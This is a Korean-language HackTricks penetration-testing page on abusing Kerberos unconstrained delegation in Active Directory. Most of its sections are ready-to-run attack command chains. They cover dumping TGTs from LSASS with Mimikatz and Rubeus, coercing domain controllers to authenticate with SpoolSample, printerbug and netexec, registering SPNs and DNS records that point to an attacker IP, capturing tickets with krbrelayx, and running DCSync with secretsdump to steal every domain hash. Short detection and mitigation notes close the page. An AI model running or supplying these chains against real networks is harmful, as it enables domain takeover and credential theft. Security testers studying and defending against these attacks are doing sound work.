# <span class="translation-source-anchor" id="unconstrained-delegation"></span>무제약 위임

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="unconstrained-delegation-1"></span>제약 없는 위임

도메인 관리자는 도메인 내의 모든 **컴퓨터**에 이 기능을 설정할 수 있습니다. 그러면 **사용자가 로그인할** 때마다 해당 사용자의 **TGT 사본**이 DC가 제공하는 **TGS에 포함되어 전송되고** **LSASS 메모리에 저장됩니다**. 따라서 해당 컴퓨터에 관리자 권한이 있으면 **티켓을 덤프하고 사용자를 가장**하여 어떤 컴퓨터에서든 활동할 수 있습니다.

따라서 도메인 관리자가 "제약 없는 위임" 기능이 활성화된 컴퓨터에 로그인하고 해당 컴퓨터에서 로컬 관리자 권한을 가지고 있다면, 티켓을 덤프하고 도메인 관리자를 어디서든 가장할 수 있습니다(도메인 권한 상승).

[userAccountControl](<https://msdn.microsoft.com/en-us/library/ms680832(v=vs.85).aspx>) 특성에 [ADS_UF_TRUSTED_FOR_DELEGATION](<https://msdn.microsoft.com/en-us/library/aa772300(v=vs.85).aspx>)이 포함되어 있는지 확인하여 이 특성을 가진 **컴퓨터 개체를 찾을** 수 있습니다. ‘(userAccountControl:1.2.840.113556.1.4.803:=524288)’ LDAP 필터로 확인할 수 있으며, powerview도 이 방법을 사용합니다:

```bash
# List unconstrained computers
## Powerview
## A DCs always appear and might be useful to attack a DC from another compromised DC from a different domain (coercing the other DC to authenticate to it)
Get-DomainComputer –Unconstrained –Properties name
Get-DomainUser -LdapFilter '(userAccountControl:1.2.840.113556.1.4.803:=524288)'

## ADSearch
ADSearch.exe --search "(&(objectCategory=computer)(userAccountControl:1.2.840.113556.1.4.803:=524288))" --attributes samaccountname,dnshostname,operatingsystem

# Export tickets with Mimikatz
## Access LSASS memory
privilege::debug
sekurlsa::tickets /export #Recommended way
kerberos::list /export #Another way

# Monitor logins and export new tickets
## Doens't access LSASS memory directly, but uses Windows APIs
Rubeus.exe dump
Rubeus.exe monitor /interval:10 [/filteruser:<username>] #Check every 10s for new TGTs
```

관리자(또는 피해 사용자)의 티켓을 **Mimikatz** 또는 **Rubeus를 이용한** [**티켓 전달**](pass-the-ticket.md) 방식으로 메모리에 로드합니다.\
자세한 정보: [https://www.harmj0y.net/blog/activedirectory/s4u2pwnage/](https://www.harmj0y.net/blog/activedirectory/s4u2pwnage/)<sup>[[2]](#references)</sup>\
[**ired.team에서 제약 없는 위임에 대해 자세히 알아보세요.**](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/domain-compromise-via-unrestricted-kerberos-delegation)<sup>[[2]](#references)[[3]](#references)</sup>

### <span class="translation-source-anchor" id="force-authentication"></span>**강제 인증**

공격자가 **"제약 없는 위임"이 허용된 컴퓨터를 침해할** 수 있다면, **속여서** **인쇄 서버**가 해당 컴퓨터에 **자동으로 로그인하도록** 만들고 서버 메모리에 **TGT를 저장하게** 할 수 있습니다.\
그런 다음 공격자는 **티켓 전달 공격을 수행해** 인쇄 서버 컴퓨터 계정의 사용자를 가장할 수 있습니다.

인쇄 서버가 임의의 컴퓨터에 로그인하도록 하려면 [**SpoolSample**](https://github.com/leechristensen/SpoolSample)을 사용할 수 있습니다:

```bash
.\SpoolSample.exe <printmachine> <unconstrinedmachine>
```

TGT가 도메인 컨트롤러에서 온 것이라면 [**DCSync 공격**](acl-persistence-abuse/index.html#dcsync)을 수행해 DC의 모든 해시를 얻을 수 있습니다.\
[**ired.team에서 이 공격에 대해 자세히 알아보세요.**](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/domain-compromise-via-dc-print-server-and-kerberos-delegation)<sup>[[10]](#references)</sup>

다음은 **인증을 강제하는** 다른 방법입니다:


{{#ref}}
printers-spooler-service-abuse.md
{{#endref}}

피해자가 **Kerberos**를 사용해 제약 없는 위임 호스트에 인증하도록 만드는 다른 강제 인증 수단도 모두 사용할 수 있습니다. 최신 환경에서는 접근 가능한 RPC 인터페이스에 따라 기존 PrinterBug 방식을 **PetitPotam**, **DFSCoerce**, **ShadowCoerce**, **MS-EVEN** 또는 **WebClient/WebDAV** 기반 강제 인증 방식으로 대체하는 경우가 많습니다.

### <span class="translation-source-anchor" id="abusing-a-userservice-account-with-unconstrained-delegation"></span>제약 없는 위임이 설정된 사용자/서비스 계정 악용

제약 없는 위임은 **컴퓨터 개체에만 국한되지 않습니다**. **사용자/서비스 계정**에도 `TRUSTED_FOR_DELEGATION`을 설정할 수 있습니다. 이 경우 실제로 필요한 것은 해당 계정이 **자신이 소유한 SPN**에 대한 Kerberos 서비스 티켓을 받는 것입니다.

이로 인해 매우 흔한 공격 경로 두 가지가 생깁니다:

1. 제약 없는 위임이 설정된 **사용자 계정**의 암호/해시를 탈취한 다음, 같은 계정에 **SPN을 추가**합니다.
2. 계정에 이미 하나 이상의 SPN이 있지만 그중 하나가 **오래되었거나 폐기된 호스트 이름**을 가리키는 경우, 누락된 **DNS A 레코드**를 다시 만들기만 해도 SPN 집합을 수정하지 않고 인증 흐름을 가로챌 수 있습니다.<sup>[[8]](#references)</sup>

최소한의 Linux 흐름:

```bash
# 1) Find unconstrained-delegation users and their SPNs
Get-DomainUser -LdapFilter '(userAccountControl:1.2.840.113556.1.4.803:=524288)' -Properties serviceprincipalname | ? {$_.serviceprincipalname}
findDelegation.py -target-domain <DOMAIN_FQDN> <DOMAIN>/<USER>:'<PASS>'

# 2) If needed, add a listener SPN to the compromised unconstrained user
python3 addspn.py -u '<DOMAIN>\\svc_kud' -p '<PASS>' \
  -s 'HOST/kud-listener.<DOMAIN_FQDN>' --target-type samname <DC_IP>

# 3) Make the hostname resolve to your attacker box
python3 dnstool.py -u '<DOMAIN>\\svc_kud' -p '<PASS>' \
  -r 'kud-listener.<DOMAIN_FQDN>' -a add -t A -d <ATTACKER_IP> <DC_IP>

# 4) Start krbrelayx with the unconstrained user's Kerberos material
#    For user accounts, the salt is usually UPPERCASE_REALM + samAccountName
python3 krbrelayx.py --krbsalt '<DOMAIN_FQDN_UPPERCASE>svc_kud' --krbpass '<PASS>' -dc-ip <DC_IP>

# 5) Coerce the DC/target server to authenticate to the SPN you own
python3 printerbug.py '<DOMAIN>/svc_kud:<PASS>'@<DC_FQDN> kud-listener.<DOMAIN_FQDN>
# Or swap the coercion primitive for PetitPotam / DFSCoerce / Coercer if needed

# 6) Reuse the captured ccache for DCSync or lateral movement
KRB5CCNAME=DC1\\$@<DOMAIN_FQDN>_krbtgt@<DOMAIN_FQDN>.ccache \
  secretsdump.py -k -no-pass -just-dc <DOMAIN_FQDN>/ -dc-ip <DC_IP>
```

Notes:

- 제약 없는 위임이 설정된 주체가 **서비스 계정**이고, 도메인에 가입된 호스트에서 코드를 실행할 수는 없으며 해당 계정의 자격 증명만 있는 경우 특히 유용합니다.
- 대상 사용자에게 이미 **오래된 SPN**이 있다면, 해당 **DNS 레코드**를 다시 만드는 편이 AD에 새 SPN을 기록하는 것보다 탐지될 가능성이 낮을 수 있습니다.
- 최근 Linux 중심 공격 기법에서는 `addspn.py`, `dnstool.py`, `krbrelayx.py`와 인증 강제 기법 하나를 사용합니다. 이 공격 흐름을 완성하기 위해 Windows 호스트를 건드릴 필요는 없습니다.

### <span class="translation-source-anchor" id="abusing-unconstrained-delegation-with-an-attacker-created-computer"></span>공격자가 만든 컴퓨터를 이용한 제약 없는 위임 악용

최신 도메인에는 대개 `MachineAccountQuota > 0`(기본값 10)이 설정되어 있어, 인증된 모든 주체가 최대 N개의 컴퓨터 개체를 만들 수 있습니다. 또한 `SeEnableDelegationPrivilege` 토큰 권한(또는 이에 상응하는 권한)이 있으면, 새로 만든 컴퓨터를 제약 없는 위임을 신뢰하도록 설정해 권한이 높은 시스템에서 들어오는 TGT를 수집할 수 있습니다.<sup>[[1]](#references)</sup>

상위 수준의 흐름:

1) 제어할 수 있는 컴퓨터 만들기

```bash
# Impacket addcomputer.py (any authenticated user if MachineAccountQuota > 0)
addcomputer.py -computer-name <FAKEHOST> -computer-pass '<Strong.Passw0rd>' -dc-ip <DC_IP> <DOMAIN>/<USER>:'<PASS>'
```

2) 가짜 호스트 이름을 도메인 내부에서 확인할 수 있도록 설정하기

```bash
# krbrelayx dnstool.py - add an A record for the host FQDN to point to your listener IP
python3 dnstool.py -u '<DOMAIN>\\<FAKEHOST>$' -p '<Strong.Passw0rd>' \
  --action add --record <FAKEHOST>.<DOMAIN_FQDN> --type A --data <ATTACKER_IP> \
  -dns-ip <DC_IP> <DC_FQDN>
```

3) 공격자가 제어하는 컴퓨터에서 제약 없는 위임 활성화하기

```bash
# Requires SeEnableDelegationPrivilege (commonly held by domain admins or delegated admins)
# BloodyAD example
bloodyAD -d <DOMAIN_FQDN> -u <USER> -p '<PASS>' --host <DC_FQDN> add uac '<FAKEHOST>$' -f TRUSTED_FOR_DELEGATION
```

작동 원리: 제약 없는 위임이 설정된 컴퓨터의 LSA는 들어오는 TGT를 캐시합니다. DC나 권한이 높은 서버가 가짜 호스트에 인증하도록 유도하면 해당 컴퓨터 계정의 TGT가 저장되고 내보낼 수 있습니다.

4) 내보내기 모드로 krbrelayx를 시작하고 Kerberos 자료 준비하기

```bash
# Older labs often use RC4/NT hashes, but modern domains frequently negotiate AES for machine accounts.
# Prefer supplying the AES key directly, or derive it from the known password+salt if needed.
python3 krbrelayx.py --aesKey <AES256_KEY> -dc-ip <DC_IP>

# Alternative if you know the password and correct Kerberos salt:
python3 krbrelayx.py --krbpass '<Strong.Passw0rd>' --krbsalt '<CASE_SENSITIVE_SALT>' -dc-ip <DC_IP>
```

5) DC/서버가 가짜 호스트에 인증하도록 유도하기

```bash
# netexec (CME fork) coerce_plus module supports multiple coercion vectors
# Common options: METHOD=PrinterBug|PetitPotam|DFSCoerce|MSEven
netexec smb <DC_FQDN> -u '<FAKEHOST>$' -p '<Strong.Passw0rd>' -M coerce_plus -o LISTENER=<FAKEHOST>.<DOMAIN_FQDN> METHOD=PrinterBug
```

컴퓨터가 인증하면 krbrelayx가 ccache 파일을 저장합니다. 예:

```
Got ticket for DC1$@DOMAIN.TLD [krbtgt@DOMAIN.TLD]
Saving ticket in DC1$@DOMAIN.TLD_krbtgt@DOMAIN.TLD.ccache
```

6) 캡처한 DC 컴퓨터 계정의 TGT를 사용해 DCSync 수행하기

```bash
# Create a krb5.conf for the realm (netexec helper)
netexec smb <DC_FQDN> --generate-krb5-file krb5.conf
sudo tee /etc/krb5.conf < krb5.conf

# Use the saved ccache to DCSync (netexec helper)
KRB5CCNAME=DC1$@DOMAIN.TLD_krbtgt@DOMAIN.TLD.ccache \
  netexec smb <DC_FQDN> --use-kcache --ntds

# Alternatively with Impacket (Kerberos from ccache)
KRB5CCNAME=DC1$@DOMAIN.TLD_krbtgt@DOMAIN.TLD.ccache \
  secretsdump.py -just-dc -k -no-pass <DOMAIN>/ -dc-ip <DC_IP>
```

참고 사항 및 요구 사항:

- `MachineAccountQuota > 0`를 사용하면 권한이 없는 사용자도 컴퓨터를 만들 수 있습니다. 그렇지 않으면 명시적인 권한이 필요합니다.
- 컴퓨터에 `TRUSTED_FOR_DELEGATION`을 설정하려면 `SeEnableDelegationPrivilege`(또는 도메인 관리자 권한)가 필요합니다.
- DC가 FQDN으로 가짜 호스트에 연결할 수 있도록 이름 확인(DNS A 레코드)을 설정하세요.
- 인증을 강제하려면 사용할 수 있는 벡터(PrinterBug/MS-RPRN, EFSRPC/PetitPotam, DFSCoerce, MS-EVEN 등)가 필요합니다. 가능하다면 DC에서 이를 비활성화하세요.
- 피해자 계정에 **"계정이 민감한 계정이며 위임할 수 없음"** 으로 표시되어 있거나 **Protected Users**의 구성원인 경우, 전달된 TGT가 서비스 티켓에 포함되지 않으므로 이 공격 체인으로 재사용 가능한 TGT를 얻을 수 없습니다.<sup>[[9]](#references)</sup>
- 인증 클라이언트/서버에서 **Credential Guard**가 활성화되어 있으면 Windows는 **Kerberos 비제한 위임**을 차단하며, 이로 인해 운영자 관점에서 유효한 강제 유도 경로가 실패할 수 있습니다.

탐지 및 보안 강화 방안:

- UAC에서 `TRUSTED_FOR_DELEGATION`이 설정된 경우, 이벤트 ID 4741(컴퓨터 계정 생성) 및 4742/4738(컴퓨터/사용자 계정 변경)에 대한 경고를 설정합니다.
- 도메인 영역에서 비정상적인 DNS A 레코드 추가를 모니터링합니다.
- 예상치 못한 호스트에서 4768/4769 이벤트가 급증하거나, DC가 아닌 호스트에 대해 DC 인증이 발생하는지 살펴봅니다.
- `SeEnableDelegationPrivilege`를 최소한의 사용자에게만 제한하고, 가능한 경우 `MachineAccountQuota=0`으로 설정하며, DC에서 Print Spooler를 비활성화합니다. LDAP 서명 및 채널 바인딩을 적용합니다.

### <span class="translation-source-anchor" id="mitigation"></span>완화

- DA/Admin 로그인을 특정 서비스로 제한합니다.
- 권한이 높은 계정에 "계정이 민감한 계정이며 위임할 수 없음"을 설정합니다.

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [HTB: Delegate — SYSVOL 자격 증명 → 표적 Kerberoast → 비제한 위임 → DCSync로 DA 획득](https://0xdf.gitlab.io/2025/09/12/htb-delegate.html)
- [2] [harmj0y – S4U2Pwnage](https://www.harmj0y.net/blog/activedirectory/s4u2pwnage/)
- [3] [ired.team – 무제한 위임을 통한 도메인 침해](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/domain-compromise-via-unrestricted-kerberos-delegation)
- [4] [krbrelayx](https://github.com/dirkjanm/krbrelayx)
- [5] [Impacket addcomputer.py](https://github.com/fortra/impacket)
- [6] [BloodyAD](https://github.com/CravateRouge/bloodyAD)
- [7] [netexec (CME 포크)](https://github.com/Pennyw0rth/NetExec)
- [8] [Praetorian – Active Directory의 비제한 위임](https://www.praetorian.com/blog/unconstrained-delegation-active-directory/)
- [9] [Microsoft Learn – Protected Users 보안 그룹](https://learn.microsoft.com/en-us/windows-server/security/credentials-protection-and-management/protected-users-security-group)
- [10] [ired.team – DC 프린트 서버 및 Kerberos 위임을 통한 도메인 침해](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/domain-compromise-via-dc-print-server-and-kerberos-delegation)

{{#include ../../banners/hacktricks-training.md}}
